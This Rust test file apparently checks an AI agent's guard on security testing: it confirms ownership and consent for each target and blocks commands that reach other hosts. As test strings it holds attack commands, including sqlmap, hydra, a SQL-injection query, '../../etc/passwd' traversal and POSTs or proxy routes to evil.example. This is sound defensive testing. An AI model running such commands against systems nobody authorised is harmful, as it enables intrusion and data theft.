use super::*;
use crate::agent::Agent;
use crate::mock_server::{MockServer, Reply};
use crate::config::PermissionMode;
use crate::permissions::PermissionEngine;
use crate::tools::AppState;
use std::sync::Arc;

fn reading(targets: &[&str], whose: &str, words: &str) -> Reading {
    Reading { attack: true, targets: targets.iter().map(|t| t.to_string()).collect(), whose: whose.into(), words: words.into() }
}

fn scope(targets: &[&str]) -> Scope {
    Scope { targets: targets.iter().map(|t| Target::read(t).expect(t)).collect(), ..Default::default() }
}

#[test]
fn an_address_is_read_with_its_port_and_a_name_is_none() {
    let read = |t: &str| Target::read(t).map(|t| t.shown());
    assert_eq!(read("http://127.0.0.1:8080/login").as_deref(), Some("127.0.0.1:8080"));
    assert_eq!(read("http://127.0.0.1/").as_deref(), Some("127.0.0.1:80"), "one service of a machine");
    assert_eq!(read("127.0.0.1").as_deref(), Some("127.0.0.1"));
    assert_eq!(read("http://shop.example:80").as_deref(), Some("shop.example:80"));
    assert_eq!(read("https://shop.example/x").as_deref(), Some("shop.example"), "a site is the whole of it");
    assert_eq!(read("[::1]:9000").as_deref(), Some("[::1]:9000"));
    assert!(read("my shop").is_none() && read("shop").is_none() && read("").is_none());
}

#[test]
fn a_target_is_the_named_port_and_nothing_beside_it() {
    let one = scope(&["http://localhost:8653"]);
    for same in ["127.0.0.1", "localhost", "127.1.2.3", "[::1]", "0.0.0.0"] {
        assert!(one.covers(same, Some(8653)), "{same}");
        assert!(!one.covers(same, Some(8081)) && !one.covers(same, None), "{same}");
    }
    let site = scope(&["https://www.shop.example"]);
    assert!(site.covers("shop.example", Some(443)) && site.covers("api.shop.example", None));
    assert!(!site.covers("othershop.example", None) && !site.covers("shop.example.net", None) && !site.covers("127.0.0.1", Some(443)));
}

#[test]
fn whose_it_is_comes_from_what_the_person_wrote() {
    let typed = "Get into the shop at http://shop.example:8080 please. It is my own practice shop.";
    let no = |_: &Target| false;
    let go = decide(&reading(&["http://shop.example:8080"], "own", "It is my own practice shop"), typed, &no);
    assert_eq!(go, Verdict::Go(scope(&["shop.example:8080"]).targets));
    // Words the person never wrote, none, or only the target's name.
    for words in ["the owner has agreed", "", "http://shop.example:8080"] {
        assert!(matches!(decide(&reading(&["http://shop.example:8080"], "allowed", words), typed, &no), Verdict::Ask(..)), "{words}");
    }
    assert!(matches!(decide(&reading(&["http://shop.example:8080"], "unsaid", ""), typed, &|_| true), Verdict::Go(_)), "said before");
    assert!(matches!(decide(&reading(&["http://shop.example:8080"], "others", ""), typed, &|_| true), Verdict::Decline(_)));
    assert_eq!(decide(&Reading { attack: false, ..reading(&["x"], "others", "") }, typed, &no), Verdict::Clear);
    // A target that the question made up is none.
    assert_eq!(decide(&reading(&["http://bank.example"], "unsaid", ""), typed, &no), Verdict::Narrow);
    assert_eq!(decide(&reading(&["OpenSSL"], "unsaid", ""), "Is OpenSSL safe?", &no), Verdict::Narrow);
    // Nor does a server of one's own without an address make a test of it.
    assert_eq!(decide(&reading(&["server"], "own", "my server"), "Run the tests against my server.", &no), Verdict::Narrow);
    // What runs on this machine is the person's.
    assert!(matches!(decide(&reading(&["127.0.0.1:3000"], "unsaid", ""), "find holes in 127.0.0.1:3000", &no), Verdict::Go(_)));
    assert!(matches!(decide(&reading(&["127.0.0.1:3000", "shop.example"], "unsaid", ""), "holes in 127.0.0.1:3000 and shop.example", &no), Verdict::Ask(..)));
}

#[test]
fn a_reply_is_read_however_it_is_wrapped() {
    let got = parse("<think>{}</think>Sure:\n```json\n{\"tries\": \"true\", \"targets\": [{\"address\": \"a.example\"}, \"\"], \"whose\": \"Own\", \"words\": \"my  shop\"}\n```").unwrap();
    assert_eq!(got, reading(&["a.example"], "own", "my shop"));
    assert!(parse("no").is_none() && !parse("{}").unwrap().attack);
}

/// `host:port plain` of each place a command goes to.
fn aims(command: &str) -> Vec<String> {
    aims::shell(command).iter().map(|a| format!("{}{}", a.shown(), if a.plain { " plain" } else { "" })).collect()
}

#[test]
fn a_command_goes_where_it_connects_and_a_payload_is_no_place() {
    assert_eq!(aims("curl -s http://127.0.0.1:8653/cover?url=http://127.0.0.1:8654/x"), ["127.0.0.1:8653 plain"]);
    assert_eq!(aims("curl -s -d 'url=http://169.254.169.254/' http://a.example/go"), ["a.example:80"]);
    assert_eq!(aims("curl -s -H 'Referer: http://b.example/' -o out.html https://a.example/"), ["a.example:443"]);
    assert_eq!(aims("B=http://a.example:81; for p in x y; do curl -s \"$B/$p\"; done"), ["a.example:81 plain"]);
    assert_eq!(aims("for p in 8000 8081; do curl -s http://127.0.0.1:$p/; done"), ["127.0.0.1:8000 plain", "127.0.0.1:8081 plain"]);
    assert_eq!(aims("curl -s --resolve shop.example:8081:127.0.0.1 http://shop.example:8081/"), ["127.0.0.1:8081", "shop.example:8081 plain"]);
    assert_eq!(aims("nmap -p 1-10000 --open 127.0.0.1"), ["127.0.0.1"]);
    assert_eq!(aims("sqlmap -u 'https://a.example/i?id=1' --batch --output-dir=/tmp/x"), ["a.example:443"]);
    assert_eq!(aims("timeout 60 hydra -l admin -P words.txt ssh://a.example"), ["a.example:22"]);
    // Text about places, and programs that get things.
    for text in ["echo 'see https://a.example' > report.md", "cat > r.md <<'EOF'\nhttps://a.example/x\nEOF", "git clone https://a.example/tool.git", "pip install sqlmap==1.8", "grep -rn 10.0.0.1 .", "python3 app.py --version 1.2.3"] {
        assert_eq!(aims(text), Vec::<String>::new(), "{text}");
    }
}

#[test]
fn reading_a_page_is_told_from_trying_one() {
    assert_eq!(aims("curl -sL https://docs.example/guide?page=2"), ["docs.example:443 plain"]);
    for tried in ["curl 'https://a.example/i?id=1%27%20or%201=1'", "curl https://a.example/../../etc/passwd", "curl -X POST https://a.example/", "curl -b 'role=admin' https://a.example/", "curl -u admin:admin https://a.example/", "wget --post-data=x=1 https://a.example/"] {
        assert!(!aims(tried).is_empty() && aims(tried).iter().all(|a| !a.ends_with("plain")), "{tried}: {:?}", aims(tried));
    }
}

#[test]
fn a_search_does_not_name_what_is_tested() {
    let s = scope(&["https://shop.example"]).targets;
    assert_eq!(without_addresses("flask 2.0 jwt none bypass", &s).as_deref(), Some("flask 2.0 jwt none bypass"));
    assert_eq!(without_addresses("http://127.0.0.1:8653 sql injection login", &[]).as_deref(), Some("sql injection login"));
    assert_eq!(without_addresses("shop.example login holes", &s).as_deref(), Some("login holes"));
    assert_eq!(without_addresses("shop.example opening hours", &[]).as_deref(), Some("shop.example opening hours"));
    assert_eq!(without_addresses("http://192.168.0.7/", &[]), None);
    assert_eq!(without_addresses("how does localhost work in node.js 1.2.3.4", &[]).as_deref(), Some("how does localhost work in node.js 1.2.3.4"));
}

#[test]
fn the_name_of_a_thing_is_no_address() {
    for thing in ["Node.js", "node.js,", "\"Three.js\"", "package.json", "index.html", "95", "2026", "(50)", "26.15.1", "2.0"] {
        assert!(names_a_thing(thing), "{thing}");
    }
    for address in ["shop.example", "site:shop.example", "a.js:8080", "http://a.js", "a.js/login", "db.corp", "10.0.0.7", "crates.rs", "x.net", "install.sh", "files.zip", "js", "1.2.3.4", "2130706433", "95:80"] {
        assert!(!names_a_thing(address), "{address}");
    }
}

/// Answers every question with `0`.
struct Says(&'static str, std::sync::atomic::AtomicUsize);

impl crate::ui::Prompter for Says {
    fn ask_permission(&self, _: &str, _: &Value, _: &str) -> crate::ui::PermissionChoice {
        crate::ui::PermissionChoice::Allow
    }
    fn ask_question(&self, questions: &Value) -> Result<String, String> {
        assert!(questions[0]["question"].as_str().is_some_and(|q| q.contains(RISK)), "{questions}");
        self.1.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        Ok(format!("Question: x\nAnswer: {}", self.0))
    }
}

fn agent(dir: &Path, url: &str, prompter: Option<Arc<Says>>) -> Agent {
    let runtime = crate::tools::tests::test_runtime(dir, url, 200_000, usize::MAX);
    let permissions = Arc::new(PermissionEngine::new(dir.into(), vec![], PermissionMode::BypassPermissions, true, &Default::default(), &[], &[]));
    let state = Arc::new(AppState::default());
    state.scope.in_tests.store(true, std::sync::atomic::Ordering::SeqCst);
    let interactive = prompter.is_some();
    let prompter: Arc<dyn crate::ui::Prompter> = match prompter {
        Some(p) => p,
        None => Arc::new(crate::ui::DenyPrompter),
    };
    Agent::build(runtime, permissions, state, None, format!("scope-{}", uuid::Uuid::new_v4().simple()), dir.join(".meccha-test/session"), Vec::new(), prompter, interactive, 0, usize::MAX, "You are a test agent.".into(), "test".into(), None, Vec::new())
}

fn says(attack: bool, target: &str, whose: &str, words: &str) -> Reply {
    Reply::Text(json!({"tries": attack, "targets": [target], "whose": whose, "words": words}).to_string())
}

/// The answer to the question whose it is, from now on.
fn answers_with(server: &MockServer, reply: Reply) {
    let mut side = server.side.lock().unwrap();
    side.retain(|(marker, _)| marker != SORTS);
    side.push((SORTS.into(), reply));
}

const SORTS: &str = "You only sort it";

fn tries(url: &str) -> Reply {
    Reply::Tool { name: "Bash".into(), input: json!({"command": format!("curl -s -X POST {url}")}) }
}

#[tokio::test]
async fn without_the_owners_word_nothing_is_tried_and_one_sentence_starts_it() {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![tries("http://shop.invalid/login"), tries("http://other.invalid/login"), Reply::Text("There is no such name.".into())]).await;
    let mut agent = agent(dir.path(), &server.url, None);
    answers_with(&server, says(true, "http://shop.invalid", "unsaid", ""));
    let first = agent.run_turn("Find a way into http://shop.invalid", &None).await;
    assert!(!first.is_error && first.result.starts_with(UNTRIED) && first.result.contains("http://shop.invalid"), "{}", first.result);
    // The call waited for the answer and never ran.
    let refused = agent.messages.iter().any(|m| serde_json::to_string(m).unwrap().contains("Not run: nobody with a say in it"));
    assert!(refused || server.bodies.lock().unwrap().is_empty());
    server.bodies.lock().unwrap().clear();
    answers_with(&server, says(true, "http://shop.invalid", "own", "it is mine"));
    let second = agent.run_turn("Yes, it is mine.", &None).await;
    assert!(second.result.starts_with("There is no such name."), "{}", second.result);
    // Another target in its place is refused, even where all is allowed.
    let bodies = server.bodies.lock().unwrap();
    let last = bodies.last().unwrap().to_string();
    assert!(last.contains("May be tried: shop.invalid") && last.contains("no such name, it leads nowhere"), "{last}");
    assert!(last.contains("Not run: this reaches other.invalid"), "{last}");
}

#[tokio::test]
async fn what_the_owner_did_not_agree_to_is_declined_and_the_rest_is_untouched() {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![tries("http://shop.invalid/"), Reply::Text("Tidy now.".into())]).await;
    let mut agent = agent(dir.path(), &server.url, None);
    answers_with(&server, says(true, "http://shop.invalid", "others", ""));
    let result = agent.run_turn("Rob the customers of http://shop.invalid", &None).await.result;
    assert!(result.contains("I will not do it"), "{result}");
    answers_with(&server, says(false, "", "unsaid", ""));
    let mut last = agent.run_turn("Tidy up my notes", &None).await.result;
    if last != "Tidy now." {
        last = agent.run_turn("Tidy up my notes", &None).await.result;
    }
    assert_eq!(last, "Tidy now.");
    assert!(!agent.tool_context().state.scope.unsettled());
}

#[tokio::test]
async fn the_person_is_asked_once_for_a_target() {
    let dir = tempfile::tempdir().unwrap();
    let step = || Reply::Tool { name: "Bash".into(), input: json!({"command": "touch begun | cat"}) };
    let server = MockServer::start(vec![step(), Reply::Text("one".into()), step(), Reply::Text("two".into())]).await;
    answers_with(&server, says(true, "http://shop.invalid", "unsaid", ""));
    let person = Arc::new(Says(AGREED, Default::default()));
    let mut agent = agent(dir.path(), &server.url, Some(person.clone()));
    // There is no screen here, so what the person has to know comes with it.
    let first = agent.run_turn("Find a way into http://shop.invalid", &None).await.result;
    assert!(first.starts_with("one\n\nMeccha cannot watch"), "{first}");
    assert_eq!(agent.run_turn("Look again for a way into http://shop.invalid", &None).await.result, "two");
    assert_eq!(person.1.load(std::sync::atomic::Ordering::SeqCst), 1);
    assert!(agent.tool_context().state.scope.current().is_some_and(|s| s.covers("shop.invalid", None)));
}

/// Once for a target, not per command; only a clear yes lets them run.
#[tokio::test]
async fn the_person_says_once_whether_the_commands_of_a_test_need_a_question() {
    for (answer, free) in [(FREELY, Some(true)), (EACH, Some(false)), ("go for it", Some(false)), ("No", None)] {
        let dir = tempfile::tempdir().unwrap();
        let server = MockServer::start(vec![Reply::Text("x".into())]).await;
        let person = Arc::new(Says(answer, Default::default()));
        let ctx = agent(dir.path(), &server.url, Some(person.clone())).tool_context();
        let targets = scope(&["http://127.0.0.1:8080/"]).targets;
        for _ in 0..2 {
            let said = match freed(&ctx, &mut targets.clone()) {
                Freed::Yes => Some(true),
                Freed::Each => Some(false),
                Freed::No(names) => {
                    assert_eq!(names, "127.0.0.1:8080");
                    None
                }
            };
            assert_eq!(said, free, "{answer}");
        }
        let asked = person.1.load(std::sync::atomic::Ordering::SeqCst);
        assert_eq!(asked, if free.is_some() { 1 } else { 2 }, "{answer}");
        // One question never covers a second target: another port is one.
        freed(&ctx, &mut scope(&["http://127.0.0.1:8081/"]).targets);
        assert_eq!(person.1.load(std::sync::atomic::Ordering::SeqCst), asked + 1);
        // Where nothing holds the commands nothing is offered, and in a mode
        // that asks about none there is nothing to offer.
        assert!(held(&ctx, &targets, true).is_none());
        ctx.permissions.set_mode(PermissionMode::Default);
        assert!(matches!(held(&ctx, &targets, true), Some(Err(why)) if why.contains("cannot watch")));
        assert!(held(&ctx, &targets, false).is_none() && held(&ctx, &[], true).is_none());
    }
}

/// Two targets in one request stand in one question in full, and it can be
/// answered for one of them.
#[tokio::test]
async fn of_two_named_targets_one_alone_can_be_agreed_to() {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![Reply::Text("x".into())]).await;
    let two = || scope(&["http://127.0.0.1:8080/", "http://127.0.0.1:8081/"]).targets;
    assert_eq!(alone(&two(), "")[1]["label"], "Only 127.0.0.1:8081");
    assert!(alone(&two()[..1], "").is_empty());
    for whose in [false, true] {
        let person = Arc::new(Says("Only 127.0.0.1:8081", Default::default()));
        let ctx = agent(dir.path(), &server.url, Some(person.clone())).tool_context();
        let mut targets = two();
        if whose {
            assert!(ask(&ctx, &mut targets, "", true).is_some());
        } else {
            assert!(matches!(freed(&ctx, &mut targets), Freed::Yes));
        }
        assert_eq!(targets, two()[1..]);
        assert_eq!(left(&two(), &targets), ["127.0.0.1:8080: asked about it just now, the person said to leave it alone"]);
        // The other is not brought up again by the work.
        assert_eq!(also(&ctx, "127.0.0.1:8080", "").await, May::Not);
        assert_eq!(person.1.load(std::sync::atomic::Ordering::SeqCst), 1);
    }
}

#[tokio::test]
async fn a_tested_name_leads_where_it_did_when_that_was_agreed() {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![Reply::Text("x".into())]).await;
    let ctx = agent(dir.path(), &server.url, None).tool_context();
    ctx.state.scope.set(Some(scope(&["127.0.0.1:80"])));
    assert!(names_file(&ctx).is_none());
    std::fs::create_dir_all(&ctx.session_dir).unwrap();
    let mut named = scope(&["http://shop.example/"]);
    named.targets[0].ips = vec!["203.0.113.7".parse().unwrap()];
    ctx.state.scope.set(Some(named));
    let text = std::fs::read_to_string(names_file(&ctx).unwrap()).unwrap();
    assert!(text.starts_with("203.0.113.7 shop.example\n") && (!cfg!(target_os = "linux") || text.contains("localhost")), "{text}");
}

/// A helper that only looks, while 192.0.2.7:8080 may be tested; what it
/// hears for a command.
async fn looker_hears(id: &str, command: &str) -> Option<String> {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![]).await;
    let mut agent = agent(dir.path(), &server.url, None);
    agent.session_id = id.into();
    crate::permissions::note_looker(id);
    let ctx = agent.tool_context();
    ctx.state.scope.set(Some(scope(&["http://192.0.2.7:8080/", "https://shop.example/"])));
    not_a_lookers(&ctx, "Bash", &json!({"command": command})).await
}

#[tokio::test]
async fn a_helper_that_only_looks_sends_data_to_the_agreed_target() {
    for command in [
        "curl -s -X POST http://192.0.2.7:8080/login -d 'mail=a@b.example&site=http://evil.example/'",
        "B=http://192.0.2.7:8080; curl -si -H 'Origin: https://evil.example' --data-urlencode 'q=1' \"$B/search\"; curl -s ${B}/x -F a=b | head -5",
        "for p in a b; do timeout 5 curl -sd x=1 http://192.0.2.7:8080/$p; done",
        "curl -d x=1 https://shop.example/basket",
    ] {
        assert_eq!(looker_hears("looks-at-the-target", command).await, None, "{command}");
    }
}

#[tokio::test]
async fn a_helper_that_only_looks_sends_data_nowhere_else() {
    for command in [
        // The port beside it, another machine, a name under the target's.
        "curl -s -X POST http://192.0.2.7:8081/login -d a=1",
        "curl -d a=1 http://192.0.2.7/",
        "curl -d a=1 http://192.0.2.8:8080/",
        "curl -d a=1 https://shop.example:8443/",
        "curl -d a=1 https://mail.shop.example/",
        "curl -d a=1 http://192.0.2.7:8080@evil.example/",
        // Both in one command.
        "curl -d a=1 http://192.0.2.7:8080/ http://192.0.2.7:8081/",
        "curl -d a=1 http://192.0.2.7:8080/; curl -d a=1 https://evil.example/",
        "for p in 8080 8081; do curl -d a=1 http://192.0.2.7:$p/; done",
        // Led elsewhere, or not to be seen where.
        "curl -L -d a=1 http://192.0.2.7:8080/",
        "curl -d a=1 -x http://evil.example:3128 http://192.0.2.7:8080/",
        "curl -d a=1 --connect-to ::evil.example:80 http://192.0.2.7:8080/",
        "B=http://192.0.2.7:8080; B=$(cat place); curl -d a=1 $B/x.php",
        "B=http://192.0.2.7:8080; read B < place; curl -d a=1 $B/x.php",
        // Anything else that acts outside.
        "curl -d a=1 http://192.0.2.7:8080/ && git push origin main",
        "for r in a b; do git push $r main; done",
        "{ curl -d a=1 http://192.0.2.7:8081/; }",
    ] {
        assert!(looker_hears("looks-elsewhere", command).await.is_some_and(|said| said.contains("main session")), "{command}");
    }
}

#[tokio::test]
async fn a_helper_that_only_looks_acts_outside_in_no_form_the_shell_has_for_it() {
    for (command, effect) in crate::permissions::ACTS_OUTSIDE {
        assert_eq!(looker_hears("looks-in-every-form", command).await.is_some(), effect.is_some(), "{command}");
    }
}

/// A service of this machine that counts who comes.
async fn counted() -> (u16, Arc<std::sync::atomic::AtomicUsize>) {
    let service = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let (port, came) = (service.local_addr().unwrap().port(), Arc::new(std::sync::atomic::AtomicUsize::new(0)));
    let count = came.clone();
    tokio::spawn(async move {
        while service.accept().await.is_ok() {
            count.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        }
    });
    (port, came)
}

#[tokio::test]
async fn nobody_knocks_at_a_target_before_the_person_has_agreed_to_it() {
    let dir = tempfile::tempdir().unwrap();
    let ((agreed, came), (other, touched)) = (counted().await, counted().await);
    let count = |c: &Arc<std::sync::atomic::AtomicUsize>| c.load(std::sync::atomic::Ordering::SeqCst);
    let request = format!("Find the holes in http://127.0.0.1:{agreed} and http://127.0.0.1:{other}, both are mine.");
    let server = MockServer::start(vec![]).await;
    answers_with(&server, Reply::Text(json!({"tries": true, "targets": [format!("http://127.0.0.1:{agreed}"), format!("http://127.0.0.1:{other}")], "whose": "own", "words": "both are mine"}).to_string()));
    let only: &'static str = Box::leak(format!("Only 127.0.0.1:{agreed}").into_boxed_str());
    let ctx = agent(dir.path(), &server.url, Some(Arc::new(Says(only, Default::default())))).tool_context();
    ctx.state.security.note_user(&request);
    let _judging = start(&ctx, "mock", &request, &[]).unwrap();
    ctx.state.scope.heard().await;
    let answer = ctx.state.scope.open.lock().unwrap().as_ref().and_then(|o| o.answer.clone()).unwrap();
    assert!(matches!(&answer, Verdict::Go(targets) if targets.len() == 2), "{answer:?}");
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert_eq!((count(&came), count(&touched)), (0, 0), "before the answer");
    let hold: Hold = |_, _, _| {
        use crate::tools::sandbox::{Backend, Level, Net, Policy};
        Some(Ok(Policy { level: Level::ReadOnly, network: Net::Target, writable: Vec::new(), hosts: Vec::new(), backend: Backend::Landlock { abi: 4 }, auto_allow: true, proxy_port: None, held: Vec::new(), pinned: Vec::new(), own_shm: false, names: None }))
    };
    let Way::On(text) = act(&ctx, answer, true, &dir.path().join("scope.json"), hold).await else { panic!("it goes on") };
    assert!(text.contains(&format!("127.0.0.1:{agreed}: answers")) && text.contains(&format!("127.0.0.1:{other}: asked about it just now")), "{text}");
    // Nor when the work comes to it by itself.
    ctx.state.scope.open.lock().unwrap().take();
    let refused = gate(&ctx, "Browser", &json!({"action": "navigate", "url": format!("http://127.0.0.1:{other}/")})).await;
    assert!(refused.is_some());
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert_eq!((count(&came), count(&touched)), (1, 0));
}

/// A turn into which the person writes `words` after its first step, with
/// `then` as the answer about them. Every call may run. What the work does
/// next is to connect to `url`. The result, the agent, and how often it was
/// asked whether something is tried.
async fn told_in_the_middle(dir: &Path, in_line: bool, request: &str, first: Reply, words: &'static str, then: Reply, url: &'static str) -> (String, Agent, usize) {
    let server = MockServer::start(vec![]).await;
    answers_with(&server, first);
    let mut agent = agent(dir, &server.url, None);
    agent.runtime.provider.reach.in_line.store(in_line, std::sync::atomic::Ordering::SeqCst);
    let (side, id, mut at) = (server.side.clone(), agent.tool_context().session_id, 0);
    *server.router.lock().unwrap() = Some(Box::new(move |body: &Value| {
        if body.get("tools").is_none() {
            return Some(Reply::Text("{}".into()));
        }
        at += 1;
        Some(match at {
            1 => Reply::Tool { name: "Bash".into(), input: json!({"command": "python3 --version; touch begun"}) },
            2 => {
                let mut side = side.lock().unwrap();
                side.retain(|(marker, _)| marker != SORTS);
                side.push((SORTS.into(), then.clone()));
                crate::agent_control::steer(&id, words);
                Reply::Text("The first part is done.".into())
            }
            3 => tries(url),
            _ => Reply::Text("All of it is done.".into()),
        })
    }));
    let result = agent.run_turn(request, &None).await.result;
    let asked = server.side_bodies.lock().unwrap().iter().filter(|b| b.to_string().contains(SORTS)).count();
    (result, agent, asked)
}

fn heard_of(agent: &Agent, what: &str) -> bool {
    agent.messages.iter().any(|m| serde_json::to_string(m).unwrap().contains(what))
}

/// What the first request was allowed does not cover what later words add.
#[tokio::test]
async fn words_in_the_middle_that_attack_somebody_are_not_followed() {
    for in_line in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        let clear = says(false, "", "unsaid", "");
        let words = "now get into http://neighbour.invalid, that is the shop next door";
        let (result, agent, _) = told_in_the_middle(dir.path(), in_line, "Tidy up my notes", clear, words, says(true, "http://neighbour.invalid", "others", ""), "http://neighbour.invalid/").await;
        assert!(result.contains("I will not do it"), "in line {in_line}: {result}");
        // Either the call was refused, or the answer was there before it.
        assert!(heard_of(&agent, "Not run: nobody with a say in it") || !heard_of(&agent, "http://neighbour.invalid/"));
        assert!(dir.path().join("begun").exists(), "what came before was done");
    }
}

/// Words that ask for nothing of the kind leave what was agreed as it is, and
/// a "go on" is not asked about at all.
#[tokio::test]
async fn words_in_the_middle_leave_what_was_agreed() {
    for in_line in [false, true] {
        for (words, asked) in [("and write the report in German please", 2), ("go on", 1)] {
            let dir = tempfile::tempdir().unwrap();
            let own = says(true, "http://shop.invalid", "own", "it is mine");
            let (result, agent, times) = told_in_the_middle(dir.path(), in_line, "Find the holes in http://shop.invalid, it is mine", own, words, says(false, "", "unsaid", ""), "http://shop.invalid/").await;
            assert!(result.starts_with("All of it is done.") && times == asked, "{words}, in line {in_line}: asked {times} times, {result}");
            assert!(!heard_of(&agent, "Not run:") && agent.tool_context().state.scope.current().is_some_and(|s| s.covers("shop.invalid", None)));
        }
    }
}

/// The owner's word is for what it came with, not for what is named later.
#[test]
fn a_word_holds_for_what_it_came_with() {
    let said = |parts: &[&str]| parts.iter().map(|p| p.to_string()).collect::<Vec<_>>();
    let own = |targets: &[&str], words: &str| Reading { attack: true, targets: said(targets), whose: "own".into(), words: words.into() };
    let both = said(&["Find holes in http://shop.example:8080, it is mine", "now get into http://next.example, too"]);
    assert!(word_holds(&own(&["http://shop.example:8080"], "it is mine"), &both, true));
    assert!(!word_holds(&own(&["http://shop.example:8080", "http://next.example"], "it is mine"), &both, true));
    assert!(!word_holds(&own(&["http://next.example"], "it is mine"), &both[1..], false));
    // The whole machine is more than one service of it.
    assert!(!word_holds(&own(&["shop.example"], "it is mine"), &said(&["http://shop.example:8080, it is mine", "now all of shop.example"]), true));
    // The word may come after the target.
    assert!(word_holds(&own(&["http://shop.example"], "It is mine"), &said(&["Get into http://shop.example", "it is mine, by the way"]), true));
    // A request may lean on an earlier one, as before.
    assert!(word_holds(&own(&["http://shop.example"], "it is mine"), &said(&["Look again at http://shop.example"]), true));
}

/// Words behind a long request are asked about in full, and one question that
/// nobody has asked yet is about both.
#[tokio::test]
async fn new_words_are_not_cut_off_behind_a_long_request() {
    let dir = tempfile::tempdir().unwrap();
    let server = MockServer::start(vec![]).await;
    answers_with(&server, says(false, "", "unsaid", ""));
    let agent = agent(dir.path(), &server.url, None);
    agent.runtime.provider.reach.in_line.store(true, std::sync::atomic::Ordering::SeqCst);
    let ctx = agent.tool_context();
    let _judging = start(&ctx, "mock", &format!("Tidy up my notes. {}", "word ".repeat(3_000)), &[]).unwrap();
    more(&ctx, "mock", "now get into http://neighbour.invalid", &[]);
    assert!(settled(&ctx, "Bash", &json!({"command": "python3 x.py"})).await.is_none());
    let side = server.side_bodies.lock().unwrap();
    let asked: Vec<String> = side.iter().map(Value::to_string).filter(|b| b.contains(SORTS)).collect();
    assert!(asked.len() == 1 && asked[0].contains("Tidy up my notes") && asked[0].contains("now get into http://neighbour.invalid"), "{}", asked.len());
}

/// Another system of theirs comes to what was agreed, and none beside it.
#[tokio::test]
async fn words_in_the_middle_may_add_a_target_of_their_own() {
    for (url, runs) in [("http://second.invalid/", true), ("http://third.invalid/", false)] {
        let dir = tempfile::tempdir().unwrap();
        let own = says(true, "http://shop.invalid", "own", "it is mine");
        let more = says(true, "http://second.invalid", "own", "that is mine too");
        let (_, agent, _) = told_in_the_middle(dir.path(), true, "Find the holes in http://shop.invalid, it is mine", own, "and in http://second.invalid, that is mine too", more, url).await;
        let scope = agent.tool_context().state.scope.current().unwrap();
        assert!(scope.covers("shop.invalid", None) && scope.covers("second.invalid", None) && !scope.covers("third.invalid", None));
        assert_eq!(heard_of(&agent, "Not run: this reaches third.invalid"), !runs);
    }
}

/// Without anybody to ask, what is not said stops the work and is not taken
/// for granted.
#[tokio::test]
async fn words_in_the_middle_need_the_owners_word_too() {
    let dir = tempfile::tempdir().unwrap();
    let unsaid = says(true, "http://shop.invalid", "unsaid", "");
    let (result, agent, _) = told_in_the_middle(dir.path(), true, "Tidy up my notes", says(false, "", "unsaid", ""), "and find a way into http://shop.invalid", unsaid, "http://shop.invalid/").await;
    assert!(result.starts_with(ADDED) && result.contains("One sentence is enough"), "{result}");
    assert!(heard_of(&agent, "Not run: nobody with a say in it"));
}

/// `turns` one after the other: what the person writes, and what the model
/// does. Whether something is tried is answered from what is asked: `about`
/// for what names the neighbour, else no. Last result, and the questions.
async fn told_by_turns(dir: &Path, in_line: bool, turns: Vec<(&'static str, Vec<Reply>)>, about: &'static str) -> (String, Agent, Vec<String>) {
    let server = MockServer::start(vec![]).await;
    let mut agent = agent(dir, &server.url, None);
    agent.runtime.provider.reach.in_line.store(in_line, std::sync::atomic::Ordering::SeqCst);
    let asked: Arc<std::sync::Mutex<Vec<String>>> = Arc::default();
    let does: Arc<std::sync::Mutex<std::collections::VecDeque<Reply>>> = Arc::default();
    let (heard, next) = (asked.clone(), does.clone());
    *server.router.lock().unwrap() = Some(Box::new(move |body: &Value| {
        let text = body.to_string();
        if text.contains(SORTS) {
            heard.lock().unwrap().push(text.clone());
            let clear = json!({"tries": false, "targets": [], "whose": "unsaid", "words": ""}).to_string();
            // Slower than an answer in one line: the turn is over before it.
            return Some(late(Duration::from_millis(400), if text.contains("neighbour") { about } else { &clear }));
        }
        if body.get("tools").is_none() {
            return Some(Reply::Text("{}".into()));
        }
        Some(next.lock().unwrap().pop_front().unwrap_or(Reply::Text("All of it is done.".into())))
    }));
    let mut result = String::new();
    for (words, replies) in turns {
        *does.lock().unwrap() = replies.into();
        result = agent.run_turn(words, &None).await.result;
    }
    let asked = asked.lock().unwrap().clone();
    (result, agent, asked)
}

const OTHERS: &str = r#"{"tries": true, "targets": ["http://neighbour.invalid"], "whose": "others", "words": ""}"#;

/// A request that was only answered with an offer is still open. "Yes" says
/// yes to that offer, and is asked about with it.
#[tokio::test]
async fn yes_to_an_offer_is_asked_about_with_the_offer() {
    let text = |t: &str| vec![Reply::Text(t.into())];
    for in_line in [true, false] {
        for between in [false, true] {
            let mut turns = vec![("Get into http://neighbour.invalid", text("I would look at its login first. Shall I begin?"))];
            if between {
                turns.push(("What is the capital of France?", text("Paris.")));
                turns.push(("And how many people live there?", text("Two million. Shall I begin with the login now?")));
            }
            turns.push(("yes", vec![tries("http://neighbour.invalid/")]));
            let dir = tempfile::tempdir().unwrap();
            let (result, agent, asked) = told_by_turns(dir.path(), in_line, turns, OTHERS).await;
            let case = format!("in line {in_line}, turns between {between}");
            assert!(result.contains("I will not do it"), "{case}: {result}");
            assert!(heard_of(&agent, "Not run: nobody with a say in it"), "{case}");
            let last = asked.last().unwrap();
            assert!(last.contains("Get into http://neighbour.invalid") && last.contains(if between { "with the login now?" } else { "Shall I begin?" }), "{case}: {last}");
        }
    }
}

/// A harmless request that was only answered is asked about once, and what was
/// agreed before it stands.
#[tokio::test]
async fn an_open_question_is_settled_once_and_leaves_what_was_agreed() {
    let own = r#"{"tries": true, "targets": ["http://shop.invalid"], "whose": "own", "words": "it is mine"}"#;
    let runs = || vec![Reply::Tool { name: "Bash".into(), input: json!({"command": "python3 --version; touch begun"}) }];
    let turns = vec![("What does a login page do?", vec![Reply::Text("It asks who you are. Shall I list the versions here?".into())]), ("yes", runs()), ("go on", runs())];
    let dir = tempfile::tempdir().unwrap();
    let (result, agent, asked) = told_by_turns(dir.path(), true, turns, own).await;
